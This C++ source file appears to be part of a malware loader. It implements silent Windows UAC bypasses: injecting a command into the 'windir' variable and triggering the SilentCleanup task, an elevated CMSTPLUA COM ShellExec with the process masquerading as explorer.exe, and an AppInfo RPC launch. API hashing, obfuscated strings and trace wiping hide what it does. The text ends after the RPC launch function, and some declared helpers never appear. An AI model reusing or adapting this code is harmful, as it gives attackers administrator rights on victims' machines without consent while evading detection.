#include "uac.h"

#include <Windows.h>
#include <objbase.h>
#include <rpc.h>
#include <shellapi.h>
#include <taskschd.h>
#include <tlhelp32.h>
#include <winternl.h>

#include <cstddef>
#include <cstdlib>
#include <cwchar>
#include <iterator>

#include "api_resolver.h"
#include "diag_log.h"
#include "obfuscated_string.h"

using namespace rpc::api;

#if defined(_M_X64)
#include "appinfo64.h"
#endif

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "uuid.lib")

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

namespace {

constexpr DWORD kProcessDebugObjectHandle = 30;
constexpr DWORD kConsentDefault = 5;

typedef HANDLE(WINAPI* CreateToolhelp32SnapshotFn)(DWORD, DWORD);
typedef BOOL(WINAPI* Process32FirstWFn)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL(WINAPI* Process32NextWFn)(HANDLE, LPPROCESSENTRY32W);

// Every elevation method reports success before the elevated instance has
// proven it exists. Windows 11 25H2 with "Always notify" (consent=2) makes the
// Task Scheduler method return success while nothing is actually launched, so
// the loader used to exit without ever elevating. Count instances of our own
// image before and after the attempt, and only trust a method that really
// produced a new process.
template <typename T>
T Api(ApiHash hash) {
    return Resolve<T>(hash);
}

DWORD CountInstancesOfImage(const wchar_t* path) {
    const auto createSnapshot =
        Api<CreateToolhelp32SnapshotFn>(H_CreateToolhelp32Snapshot);
    const auto processFirst = Api<Process32FirstWFn>(H_Process32FirstW);
    const auto processNext = Api<Process32NextWFn>(H_Process32NextW);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);
    if (createSnapshot == nullptr ||
        processFirst == nullptr ||
        processNext == nullptr ||
        closeHandle == nullptr) {
        return 0;
    }

    const wchar_t* baseName = std::wcsrchr(path, L'\\');
    baseName = baseName != nullptr ? baseName + 1 : path;

    DWORD count = 0;
    HANDLE snapshot = createSnapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        return 0;
    }

    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    if (processFirst(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, baseName) == 0) {
                ++count;
            }
        } while (processNext(snapshot, &entry));
    }

    closeHandle(snapshot);
    return count;
}

bool WaitForNewInstance(const wchar_t* path, DWORD baseline, DWORD timeoutMs) {
    const auto sleep = Api<decltype(&Sleep)>(H_Sleep);
    if (sleep == nullptr) {
        return false;
    }

    const DWORD step = 100;
    for (DWORD waited = 0; waited < timeoutMs; waited += step) {
        if (CountInstancesOfImage(path) > baseline) {
            return true;
        }
        sleep(step);
    }
    return CountInstancesOfImage(path) > baseline;
}

// Last resorts to the ordinary UAC consent prompt. The silent paths cannot
// work when the policy is "Always notify" (consent=2), and starting a second
// copy through runas is exactly how a normal user elevates an application.
// This is a user-visible prompt by design, not a bypass.
bool TryConsentElevation(const wchar_t* executablePath, DWORD baseline) {
    const auto getLastError = Api<decltype(&GetLastError)>(H_GetLastError);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);
    if (getLastError == nullptr || closeHandle == nullptr) {
        return false;
    }

    SHELLEXECUTEINFOW executeInfo{};
    executeInfo.cbSize = sizeof(executeInfo);
    executeInfo.fMask = SEE_MASK_NOCLOSEPROCESS;
    executeInfo.lpVerb = L"runas";
    executeInfo.lpFile = executablePath;
    executeInfo.nShow = SW_SHOWNORMAL;

    if (!ShellExecuteExW(&executeInfo)) {
        const DWORD error = getLastError();
        DEBUG_ERROR(
            "stage=uac_method method=consent result=failed error=",
            error,
            '\n');
        return false;
    }

    if (executeInfo.hProcess != nullptr) {
        closeHandle(executeInfo.hProcess);
    }

    const bool confirmed = WaitForNewInstance(executablePath, baseline, 20000);
    DEBUG_LOG(
        "stage=uac_method method=consent result=",
        confirmed ? "ok" : "no_child",
        '\n');
    return confirmed;
}

constexpr ObfuscatedAscii kCommandProcessor{"cmd.exe"};
constexpr ObfuscatedAscii kExplorer{"explorer.exe"};
constexpr ObfuscatedAscii kExplorerSuffix{"\\explorer.exe"};
constexpr ObfuscatedAscii kEnvironmentKey{"Environment"};
constexpr ObfuscatedAscii kWindirValue{"windir"};
constexpr ObfuscatedAscii kPolicyKey{
    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System"};
constexpr ObfuscatedAscii kConsentValue{"ConsentPromptBehaviorAdmin"};
constexpr ObfuscatedAscii kEnableLuaValue{"EnableLUA"};
constexpr ObfuscatedAscii kTaskFolder{"\\Microsoft\\Windows\\DiskCleanup"};
constexpr ObfuscatedAscii kTaskName{"SilentCleanup"};
constexpr ObfuscatedAscii kRpcUuid{"201ef99a-7fa0-444c-9399-19ba84f12a1a"};
constexpr ObfuscatedAscii kRpcProtocol{"ncalrpc"};
constexpr ObfuscatedAscii kDesktop{"WinSta0\\Default"};
constexpr ObfuscatedAscii kWinVer{"winver.exe"};
constexpr ObfuscatedAscii kCompDefaults{"compdefaults.exe"};
constexpr ObfuscatedAscii kMoniker{
    "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}"};

const CLSID kTaskSchedulerClsid =
    {0x0F87369F, 0xA4E5, 0x4CFC, {0xBD, 0x3E, 0x73, 0xE6, 0x15, 0x45, 0x72, 0xDD}};
const IID kTaskServiceIid =
    {0x2FABA4C7, 0x4DA9, 0x4013, {0x96, 0x97, 0x20, 0xCC, 0x3F, 0xD4, 0x0F, 0x85}};
const IID kCmluaUtilIid =
    {0x6EDD6D74, 0xC007, 0x4E75, {0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C}};

typedef NTSTATUS(NTAPI* NtQueryInformationProcessFn)(
    HANDLE,
    ULONG,
    PVOID,
    ULONG,
    PULONG);
typedef NTSTATUS(NTAPI* NtRemoveProcessDebugFn)(HANDLE, HANDLE);
typedef NTSTATUS(NTAPI* NtDuplicateObjectFn)(
    HANDLE,
    HANDLE,
    HANDLE,
    PHANDLE,
    ACCESS_MASK,
    ULONG,
    ULONG);
typedef NTSTATUS(NTAPI* DbgUiSetThreadDebugObjectFn)(HANDLE);
typedef NTSTATUS(NTAPI* RtlGetVersionFn)(PRTL_OSVERSIONINFOEXW);

struct ICMLuaUtil;

struct ICMLuaUtilVtbl {
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil*, REFIID, void**);
    ULONG(STDMETHODCALLTYPE* AddRef)(ICMLuaUtil*);
    ULONG(STDMETHODCALLTYPE* Release)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* SetRasCredentials)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* SetRasEntryProperties)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* DeleteRasEntry)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* LaunchInfSection)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* LaunchInfSectionEx)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* CreateLayerDirectory)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* ShellExec)(
        ICMLuaUtil*,
        LPCWSTR,
        LPCWSTR,
        LPCWSTR,
        ULONG,
        ULONG);
};

struct ICMLuaUtil {
    ICMLuaUtilVtbl* vtable;
};

struct LocalLdrEntry {
    LIST_ENTRY inLoadOrderLinks;
    LIST_ENTRY inMemoryOrderLinks;
    LIST_ENTRY inInitializationOrderLinks;
    PVOID dllBase;
    PVOID entryPoint;
    ULONG sizeOfImage;
    UNICODE_STRING fullDllName;
    UNICODE_STRING baseDllName;
};

struct LocalPebLdrData {
    ULONG length;
    BOOLEAN initialized;
    PVOID ssHandle;
    LIST_ENTRY inLoadOrderModuleList;
    LIST_ENTRY inMemoryOrderModuleList;
    LIST_ENTRY inInitializationOrderModuleList;
};

struct LocalPeb {
    UCHAR reserved1[2];
    UCHAR beingDebugged;
    UCHAR reserved2;
    UCHAR reserved3[4];
    HANDLE mutant;
    PVOID imageBaseAddress;
    LocalPebLdrData* ldr;
    PRTL_USER_PROCESS_PARAMETERS processParameters;
};

UNICODE_STRING g_savedImagePath;
UNICODE_STRING g_savedCommandLine;
UNICODE_STRING g_savedFullDllName;
UNICODE_STRING g_savedBaseDllName;
LocalLdrEntry* g_savedLdrEntry = nullptr;
bool g_imageMasqueraded = false;
wchar_t g_fakePath[MAX_PATH * 2]{};
wchar_t g_fakeName[16]{};

void SetUnicodeString(UNICODE_STRING& target, wchar_t* buffer) {
    const SIZE_T bytes = std::wcslen(buffer) * sizeof(wchar_t);
    target.Buffer = buffer;
    target.Length = static_cast<USHORT>(bytes);
    target.MaximumLength = static_cast<USHORT>(bytes + sizeof(wchar_t));
}

bool IsCurrentProcessElevated() {
    HANDLE token = nullptr;
    TOKEN_ELEVATION elevation{};
    DWORD returned = 0;
    bool elevated = false;

    const auto openProcessToken =
        Api<decltype(&OpenProcessToken)>(H_OpenProcessToken);
    const auto getCurrentProcess =
        Api<decltype(&GetCurrentProcess)>(H_GetCurrentProcess);
    const auto getTokenInformation =
        Api<decltype(&GetTokenInformation)>(H_GetTokenInformation);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);

    if (openProcessToken != nullptr &&
        getCurrentProcess != nullptr &&
        getTokenInformation != nullptr &&
        closeHandle != nullptr &&
        openProcessToken(getCurrentProcess(), TOKEN_QUERY, &token)) {
        if (getTokenInformation(
                token,
                TokenElevation,
                &elevation,
                sizeof(elevation),
                &returned)) {
            elevated = elevation.TokenIsElevated != 0;
        }
        closeHandle(token);
    }

    return elevated;
}

TOKEN_ELEVATION_TYPE QueryElevationType() {
    HANDLE token = nullptr;
    TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;
    DWORD returned = 0;

    const auto openProcessToken =
        Api<decltype(&OpenProcessToken)>(H_OpenProcessToken);
    const auto getCurrentProcess =
        Api<decltype(&GetCurrentProcess)>(H_GetCurrentProcess);
    const auto getTokenInformation =
        Api<decltype(&GetTokenInformation)>(H_GetTokenInformation);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);

    if (openProcessToken != nullptr &&
        getCurrentProcess != nullptr &&
        getTokenInformation != nullptr &&
        closeHandle != nullptr &&
        openProcessToken(getCurrentProcess(), TOKEN_QUERY, &token)) {
        getTokenInformation(
            token,
            TokenElevationType,
            &elevationType,
            sizeof(elevationType),
            &returned);
        closeHandle(token);
    }

    return elevationType;
}

DWORD QueryPolicyDword(const auto& encodedName, DWORD defaultValue) {
    HKEY key = nullptr;
    wchar_t keyPath[96];
    wchar_t valueName[48];
    DWORD value = defaultValue;
    DWORD valueType = 0;
    DWORD valueBytes = sizeof(value);

    const auto regOpenKeyEx = Api<decltype(&RegOpenKeyExW)>(H_RegOpenKeyExW);
    const auto regQueryValueEx =
        Api<decltype(&RegQueryValueExW)>(H_RegQueryValueExW);
    const auto regCloseKey = Api<decltype(&RegCloseKey)>(H_RegCloseKey);

    kPolicyKey.Decode(keyPath);
    encodedName.Decode(valueName);

    if (regOpenKeyEx != nullptr &&
        regQueryValueEx != nullptr &&
        regCloseKey != nullptr &&
        regOpenKeyEx(
            HKEY_LOCAL_MACHINE,
            keyPath,
            0,
            KEY_READ,
            &key) == ERROR_SUCCESS) {
        if (regQueryValueEx(
                key,
                valueName,
                nullptr,
                &valueType,
                reinterpret_cast<LPBYTE>(&value),
                &valueBytes) != ERROR_SUCCESS ||
            valueType != REG_DWORD) {
            value = defaultValue;
        }
        regCloseKey(key);
    }

    SecureWipe(keyPath);
    SecureWipe(valueName);
    return value;
}

DWORD QueryBuildNumber() {
    RTL_OSVERSIONINFOEXW version{};
    version.dwOSVersionInfoSize = sizeof(version);
    const auto rtlGetVersion = Api<RtlGetVersionFn>(H_RtlGetVersion);
    if (rtlGetVersion != nullptr && NT_SUCCESS(rtlGetVersion(&version))) {
        return version.dwBuildNumber;
    }
    return 0;
}

bool GetCurrentExecutable(wchar_t (&path)[MAX_PATH * 2]) {
    const auto getModuleFileName =
        Api<decltype(&GetModuleFileNameW)>(H_GetModuleFileNameW);
    if (getModuleFileName == nullptr) {
        return false;
    }

    const DWORD length = getModuleFileName(
        nullptr,
        path,
        static_cast<DWORD>(std::size(path)));
    return length > 0 && length < std::size(path);
}

bool BuildQuotedExecutable(wchar_t (&commandLine)[MAX_PATH * 4]) {
    wchar_t executable[MAX_PATH * 2];
    if (!GetCurrentExecutable(executable)) {
        return false;
    }

    const int written = swprintf_s(
        commandLine,
        L"\"%s\"",
        executable);
    SecureWipe(executable);
    return written > 0;
}

DWORD ReadForcedUacMethod() {
    wchar_t value[8]{};
    if (GetEnvironmentVariableW(
            L"CRYPTO_UAC_METHOD",
            value,
            static_cast<DWORD>(std::size(value))) == 0) {
        return 0;
    }

    wchar_t* end = nullptr;
    const unsigned long method = std::wcstoul(value, &end, 10);
    if (end == value || *end != L'\0' ||
        (method != 34 && method != 41 && method != 59)) {
        return 0;
    }
    return static_cast<DWORD>(method);
}

void MasqueradeProcessImage() {
    LocalPeb* peb = reinterpret_cast<LocalPeb*>(
#ifdef _M_X64
        __readgsqword(0x60)
#else
        __readfsdword(0x30)
#endif
    );
    if (peb == nullptr || peb->processParameters == nullptr) {
        return;
    }

    wchar_t suffix[24]{};
    kExplorer.Decode(g_fakeName);
    kExplorerSuffix.Decode(suffix);

    const auto getWindowsDirectory =
        Api<decltype(&GetWindowsDirectoryW)>(H_GetWindowsDirectoryW);
    if (getWindowsDirectory == nullptr ||
        getWindowsDirectory(g_fakePath, MAX_PATH) == 0) {
        SecureWipe(suffix);
        return;
    }

    const size_t length = std::wcslen(g_fakePath);
    wcscat_s(g_fakePath + length, std::size(g_fakePath) - length, suffix);
    SecureWipe(suffix);

    g_savedImagePath = peb->processParameters->ImagePathName;
    g_savedCommandLine = peb->processParameters->CommandLine;
    SetUnicodeString(peb->processParameters->ImagePathName, g_fakePath);
    SetUnicodeString(peb->processParameters->CommandLine, g_fakeName);

    if (peb->ldr != nullptr) {
        LIST_ENTRY* head = &peb->ldr->inLoadOrderModuleList;
        for (LIST_ENTRY* current = head->Flink;
             current != head;
             current = current->Flink) {
            LocalLdrEntry* entry =
                CONTAINING_RECORD(current, LocalLdrEntry, inLoadOrderLinks);
            if (entry->dllBase == peb->imageBaseAddress) {
                g_savedLdrEntry = entry;
                g_savedFullDllName = entry->fullDllName;
                g_savedBaseDllName = entry->baseDllName;
                SetUnicodeString(entry->fullDllName, g_fakePath);
                SetUnicodeString(entry->baseDllName, g_fakeName);
                break;
            }
        }
    }

    g_imageMasqueraded = true;
}

void RestoreProcessImage() {
    if (!g_imageMasqueraded) {
        return;
    }

    LocalPeb* peb = reinterpret_cast<LocalPeb*>(
#ifdef _M_X64
        __readgsqword(0x60)
#else
        __readfsdword(0x30)
#endif
    );
    if (peb != nullptr && peb->processParameters != nullptr) {
        peb->processParameters->ImagePathName = g_savedImagePath;
        peb->processParameters->CommandLine = g_savedCommandLine;
    }

    if (g_savedLdrEntry != nullptr) {
        g_savedLdrEntry->fullDllName = g_savedFullDllName;
        g_savedLdrEntry->baseDllName = g_savedBaseDllName;
    }

    SecureWipe(g_fakePath);
    SecureWipe(g_fakeName);
    g_savedLdrEntry = nullptr;
    g_imageMasqueraded = false;
}

bool TryCmluaElevation(const wchar_t* executablePath, const wchar_t* parameters) {
    UNREFERENCED_PARAMETER(parameters);

    const auto coGetObject = Api<decltype(&CoGetObject)>(H_CoGetObject);
    if (coGetObject == nullptr) {
        DEBUG_ERROR("stage=uac_method method=41 result=api_missing\n");
        return false;
    }

    // Same shape as third_party/uac/uel.c: the elevation channel runs a signed system
    // binary (cmd.exe) and carries our executable as its argument. Handing
    // the channel our own unsigned exe is what fails; cmd.exe does not.
    const auto getSystemDirectory =
        Api<decltype(&GetSystemDirectoryW)>(H_GetSystemDirectoryW);
    if (getSystemDirectory == nullptr) {
        DEBUG_ERROR("stage=uac_method method=41 result=api_missing\n");
        return false;
    }

    wchar_t systemDirectory[MAX_PATH]{};
    if (getSystemDirectory(systemDirectory, static_cast<UINT>(std::size(systemDirectory))) == 0) {
        DEBUG_ERROR("stage=uac_method method=41 result=system_dir_failed\n");
        return false;
    }

    wchar_t commandProcessor[MAX_PATH * 2]{};
    swprintf_s(
        commandProcessor,
        L"%s\\cmd.exe",
        systemDirectory);
    SecureWipe(systemDirectory);

    wchar_t commandLine[MAX_PATH * 4]{};
    swprintf_s(
        commandLine,
        L"/c \"%s\" --elevated-instance",
        executablePath);

    BIND_OPTS3 bindOptions{};
    bindOptions.cbStruct = sizeof(bindOptions);
    bindOptions.dwClassContext = CLSCTX_LOCAL_SERVER;

    wchar_t moniker[96]{};
    kMoniker.Decode(moniker);

    ICMLuaUtil* utility = nullptr;
    MasqueradeProcessImage();
    const HRESULT bindResult = coGetObject(
        moniker,
        reinterpret_cast<BIND_OPTS*>(&bindOptions),
        kCmluaUtilIid,
        reinterpret_cast<void**>(&utility));
    SecureWipe(moniker);

    if (FAILED(bindResult) || utility == nullptr) {
        RestoreProcessImage();
        DEBUG_ERROR(
            "stage=uac_method method=41 phase=bind result=failed hr=",
            static_cast<unsigned long>(bindResult),
            '\n');
        return false;
    }

    // Keeping the masquerade until ShellExec returns (uel.c does the same)
    // rather than dropping it right after the bind.
    const HRESULT launchResult = utility->vtable->ShellExec(
        utility,
        commandProcessor,
        commandLine,
        nullptr,
        0,
        SW_SHOW);
    utility->vtable->Release(utility);
    RestoreProcessImage();

    SecureWipe(commandProcessor);
    SecureWipe(commandLine);

    DEBUG_LOG(
        "stage=uac_method method=41 phase=shell_exec result=",
        SUCCEEDED(launchResult) ? "ok" : "failed",
        " hr=",
        static_cast<unsigned long>(launchResult),
        '\n');
    return SUCCEEDED(launchResult);
}

bool TryTaskSchedulerElevation(const wchar_t* payloadCommand) {
    const auto getSystemDirectory =
        Api<decltype(&GetSystemDirectoryW)>(H_GetSystemDirectoryW);
    const auto regOpenKeyEx = Api<decltype(&RegOpenKeyExW)>(H_RegOpenKeyExW);
    const auto regQueryValueEx =
        Api<decltype(&RegQueryValueExW)>(H_RegQueryValueExW);
    const auto regSetValueEx = Api<decltype(&RegSetValueExW)>(H_RegSetValueExW);
    const auto regDeleteValue =
        Api<decltype(&RegDeleteValueW)>(H_RegDeleteValueW);
    const auto regCloseKey = Api<decltype(&RegCloseKey)>(H_RegCloseKey);
    const auto sendMessageTimeout =
        Api<decltype(&SendMessageTimeoutW)>(H_SendMessageTimeoutW);
    const auto coCreateInstance =
        Api<decltype(&CoCreateInstance)>(H_CoCreateInstance);
    const auto sysAllocString = Api<decltype(&SysAllocString)>(H_SysAllocString);
    const auto sysFreeString = Api<decltype(&SysFreeString)>(H_SysFreeString);
    const auto sleep = Api<decltype(&Sleep)>(H_Sleep);

    if (getSystemDirectory == nullptr ||
        regOpenKeyEx == nullptr ||
        regQueryValueEx == nullptr ||
        regSetValueEx == nullptr ||
        regDeleteValue == nullptr ||
        regCloseKey == nullptr ||
        sendMessageTimeout == nullptr ||
        coCreateInstance == nullptr ||
        sysAllocString == nullptr ||
        sysFreeString == nullptr ||
        sleep == nullptr) {
        DEBUG_ERROR("stage=uac_method method=34 result=api_missing\n");
        return false;
    }

    wchar_t systemDirectory[MAX_PATH]{};
    wchar_t commandProcessor[24]{};
    wchar_t environmentKey[32]{};
    wchar_t windirValue[24]{};
    wchar_t taskFolderName[64]{};
    wchar_t taskDisplayName[32]{};
    wchar_t poisonedWindir[MAX_PATH * 4]{};
    wchar_t originalWindir[MAX_PATH * 4]{};

    kCommandProcessor.Decode(commandProcessor);
    kEnvironmentKey.Decode(environmentKey);
    kWindirValue.Decode(windirValue);
    kTaskFolder.Decode(taskFolderName);
    kTaskName.Decode(taskDisplayName);
    getSystemDirectory(systemDirectory, MAX_PATH);

    swprintf_s(
        poisonedWindir,
        L"%s\\%s\" /c %s & REM ",
        systemDirectory,
        commandProcessor,
        payloadCommand == nullptr ? L"" : payloadCommand);

    HKEY environment = nullptr;
    DWORD originalBytes = sizeof(originalWindir);
    DWORD originalType = 0;
    bool hadOriginal = false;
    bool environmentSet = false;
    bool succeeded = false;
    ITaskService* service = nullptr;
    ITaskFolder* folder = nullptr;
    IRegisteredTask* task = nullptr;
    IRunningTask* running = nullptr;
    BSTR folderString = nullptr;
    BSTR taskString = nullptr;
    BSTR userString = nullptr;

    if (regOpenKeyEx(
            HKEY_CURRENT_USER,
            environmentKey,
            0,
            KEY_READ | KEY_SET_VALUE,
            &environment) == ERROR_SUCCESS) {
        hadOriginal = regQueryValueEx(
            environment,
            windirValue,
            nullptr,
            &originalType,
            reinterpret_cast<LPBYTE>(originalWindir),
            &originalBytes) == ERROR_SUCCESS;

        if (regSetValueEx(
                environment,
                windirValue,
                0,
                REG_SZ,
                reinterpret_cast<const BYTE*>(poisonedWindir),
                static_cast<DWORD>(
                    (std::wcslen(poisonedWindir) + 1) * sizeof(wchar_t))) ==
            ERROR_SUCCESS) {
            environmentSet = true;
            DWORD_PTR broadcastResult = 0;
            sendMessageTimeout(
                HWND_BROADCAST,
                WM_SETTINGCHANGE,
                0,
                reinterpret_cast<LPARAM>(environmentKey),
                SMTO_ABORTIFHUNG,
                2000,
                &broadcastResult);

            if (SUCCEEDED(coCreateInstance(
                    kTaskSchedulerClsid,
                    nullptr,
                    CLSCTX_INPROC_SERVER,
                    kTaskServiceIid,
                    reinterpret_cast<void**>(&service))) &&
                service != nullptr) {
                VARIANT empty{};
                VariantInit(&empty);
                if (SUCCEEDED(service->Connect(empty, empty, empty, empty))) {
                    folderString = sysAllocString(taskFolderName);
                    taskString = sysAllocString(taskDisplayName);
                    userString = sysAllocString(L"");

                    if (folderString != nullptr &&
                        taskString != nullptr &&
                        userString != nullptr &&
                        SUCCEEDED(service->GetFolder(folderString, &folder)) &&
                        folder != nullptr &&
                        SUCCEEDED(folder->GetTask(taskString, &task)) &&
                        task != nullptr) {
                        VARIANT parameters{};
                        parameters.vt = VT_NULL;
                        if (SUCCEEDED(task->RunEx(
                                parameters,
                                TASK_RUN_IGNORE_CONSTRAINTS,
                                0,
                                userString,
                                &running))) {
                            sleep(4000);
                            succeeded = true;
                        }
                    }
                }
            }
        }
    }

    if (environmentSet) {
        if (hadOriginal) {
            regSetValueEx(
                environment,
                windirValue,
                0,
                originalType,
                reinterpret_cast<const BYTE*>(originalWindir),
                originalBytes);
        } else {
            regDeleteValue(environment, windirValue);
        }

        DWORD_PTR broadcastResult = 0;
        sendMessageTimeout(
            HWND_BROADCAST,
            WM_SETTINGCHANGE,
            0,
            reinterpret_cast<LPARAM>(environmentKey),
            SMTO_ABORTIFHUNG,
            2000,
            &broadcastResult);
    }

    if (running != nullptr) {
        running->Release();
    }
    if (task != nullptr) {
        task->Release();
    }
    if (folder != nullptr) {
        folder->Release();
    }
    if (service != nullptr) {
        service->Release();
    }
    if (folderString != nullptr) {
        sysFreeString(folderString);
    }
    if (taskString != nullptr) {
        sysFreeString(taskString);
    }
    if (userString != nullptr) {
        sysFreeString(userString);
    }
    if (environment != nullptr) {
        regCloseKey(environment);
    }

    SecureWipe(systemDirectory);
    SecureWipe(commandProcessor);
    SecureWipe(environmentKey);
    SecureWipe(windirValue);
    SecureWipe(taskFolderName);
    SecureWipe(taskDisplayName);
    SecureWipe(poisonedWindir);
    SecureWipe(originalWindir);
    DEBUG_LOG(
        "stage=uac_method method=34 result=",
        succeeded ? "ok" : "failed",
        '\n');
    return succeeded;
}

#if defined(_M_X64)

NTSTATUS CreateAppInfoBinding(RPC_BINDING_HANDLE* bindingHandle) {
    const auto rpcStringBindingCompose =
        Api<decltype(&RpcStringBindingComposeW)>(H_RpcStringBindingComposeW);
    const auto rpcBindingFromStringBinding =
        Api<decltype(&RpcBindingFromStringBindingW)>(
            H_RpcBindingFromStringBindingW);
    const auto rpcStringFree = Api<decltype(&RpcStringFreeW)>(H_RpcStringFreeW);
    const auto rpcBindingFree =
        Api<decltype(&RpcBindingFree)>(H_RpcBindingFree);
    const auto rpcBindingSetAuthInfoEx =
        Api<decltype(&RpcBindingSetAuthInfoExW)>(H_RpcBindingSetAuthInfoExW);
    const auto localAlloc = Api<decltype(&LocalAlloc)>(H_LocalAlloc);
    const auto localFree = Api<decltype(&LocalFree)>(H_LocalFree);
    const auto createWellKnownSid =
        Api<decltype(&CreateWellKnownSid)>(H_CreateWellKnownSid);

    if (rpcStringBindingCompose == nullptr ||
        rpcBindingFromStringBinding == nullptr ||
        rpcStringFree == nullptr ||
        rpcBindingFree == nullptr ||
        rpcBindingSetAuthInfoEx == nullptr ||
        localAlloc == nullptr ||
        localFree == nullptr ||
        createWellKnownSid == nullptr) {
        DEBUG_ERROR("stage=uac_method method=59 result=api_missing\n");
        return RPC_S_OUT_OF_MEMORY;
    }

    *bindingHandle = nullptr;
    RPC_SECURITY_QOS_V3 qos{};
    RPC_WSTR stringBinding = nullptr;
    RPC_BINDING_HANDLE binding = nullptr;
    wchar_t uuid[48]{};
    wchar_t protocol[16]{};

    kRpcUuid.Decode(uuid);
    kRpcProtocol.Decode(protocol);

    RPC_STATUS status = rpcStringBindingCompose(
        reinterpret_cast<RPC_WSTR>(uuid),
        reinterpret_cast<RPC_WSTR>(protocol),
        nullptr,
        nullptr,
        nullptr,
        &stringBinding);
    SecureWipe(uuid);
    SecureWipe(protocol);
    if (status != RPC_S_OK) {
        return status;
    }

    status = rpcBindingFromStringBinding(stringBinding, &binding);
    rpcStringFree(&stringBinding);
    if (status != RPC_S_OK) {
        return status;
    }

    DWORD sidBytes = SECURITY_MAX_SID_SIZE;
    PSID systemSid = static_cast<PSID>(localAlloc(LPTR, sidBytes));
    if (systemSid == nullptr) {
        rpcBindingFree(&binding);
        return RPC_S_OUT_OF_MEMORY;
    }

    if (createWellKnownSid(
            WinLocalSystemSid,
            nullptr,
            systemSid,
            &sidBytes)) {
        qos.Version = 3;
        qos.ImpersonationType = RPC_C_IMP_LEVEL_IMPERSONATE;
        qos.Capabilities = RPC_C_QOS_CAPABILITIES_MUTUAL_AUTH;
        qos.IdentityTracking = 0;
        qos.Sid = systemSid;
        status = rpcBindingSetAuthInfoEx(
            binding,
            nullptr,
            RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
            RPC_C_AUTHN_WINNT,
            nullptr,
            0,
            reinterpret_cast<RPC_SECURITY_QOS*>(&qos));
    } else {
        const auto getLastError = Api<decltype(&GetLastError)>(H_GetLastError);
        status = getLastError != nullptr ? getLastError() : ERROR_GEN_FAILURE;
    }

    localFree(systemSid);
    if (status == RPC_S_OK) {
        *bindingHandle = binding;
    } else {
        rpcBindingFree(&binding);
    }

    return status;
}

bool LaunchAdminProcess(
    wchar_t* executablePath,
    DWORD startFlags,
    DWORD creationFlags,
    wchar_t* currentDirectory,
    PROCESS_INFORMATION* processInformation) {
    const auto createEvent =
        Api<decltype(&CreateEventW)>(H_CreateEventW);
    const auto waitForSingleObject =
        Api<decltype(&WaitForSingleObject)>(H_WaitForSingleObject);
    const auto closeHandle = Api<decltype(&CloseHandle)>(H_CloseHandle);
    const auto rpcBindingFree =
        Api<decltype(&RpcBindingFree)>(H_RpcBindingFree);
    const auto rpcAsyncInitialize =
        Api<decltype(&RpcAsyncInitializeHandle)>(H_RpcAsyncInitializeHandle);
    const auto rpcAsyncComplete =
        Api<decltype(&RpcAsyncCompleteCall)>(H_RpcAsyncCompleteCall);

    if (createEvent == nullptr ||
        waitForSingleObject == nullptr ||
        closeHandle == nullptr ||
        rpcBindingFree == nullptr ||
        rpcAsyncInitialize == nullptr ||
        rpcAsyncComplete == nullptr) {
        return false;
    }

    *processInformation = {};

    APP_PROCESS_INFORMATION appProcess{};
    APP_STARTUP_INFO startup{};
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;

    RPC_ASYNC_STATE asyncState{};
    RPC_BINDING_HANDLE binding = nullptr;
    wchar_t desktop[32]{};
    kDesktop.Decode(desktop);
    if (CreateAppInfoBinding(&binding) != RPC_S_OK) {
        SecureWipe(desktop);
        return false;
    }

    RPC_STATUS status = rpcAsyncInitialize(&asyncState, sizeof(asyncState));
    if (status == RPC_S_OK) {
        asyncState.NotificationType = RpcNotificationTypeEvent;
        asyncState.u.hEvent = createEvent(nullptr, FALSE, FALSE, nullptr);
        if (asyncState.u.hEvent == nullptr) {
            status = ERROR_GEN_FAILURE;
        }
    }

    bool succeeded = false;
    if (status == RPC_S_OK) {
        __try {
            RAiLaunchAdminProcess(
                &asyncState,
                binding,
                executablePath,
                executablePath,
                startFlags,
                creationFlags,
                currentDirectory,
                desktop,
                &startup,
                0,
                INFINITE,
                &appProcess,
                nullptr);

            if (waitForSingleObject(asyncState.u.hEvent, INFINITE) != WAIT_FAILED) {
                void* reply = nullptr;
                status = rpcAsyncComplete(&asyncState, &reply);
                if (status == RPC_S_OK && reply == nullptr) {
                    processInformation->hProcess =
                        reinterpret_cast<HANDLE>(appProcess.ProcessHandle);
                    processInformation->hThread =
                        reinterpret_cast<HANDLE>(appProcess.ThreadHandle);
                    processInformation->dwProcessId =
                        static_cast<DWORD>(appProcess.ProcessId);
                    processInformation->dwThreadId =
                        static_cast<DWORD>(appProcess.ThreadId);
                    succeeded = true;
                }
            }
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            succeeded = false;
        }

        if (asyncState.u.hEvent != nullptr) {
            closeHandle(asyncState.u.hEvent);
        }
    }

    SecureWipe(desktop);
    rpcBindingFree(&binding);
    return succeeded;
}

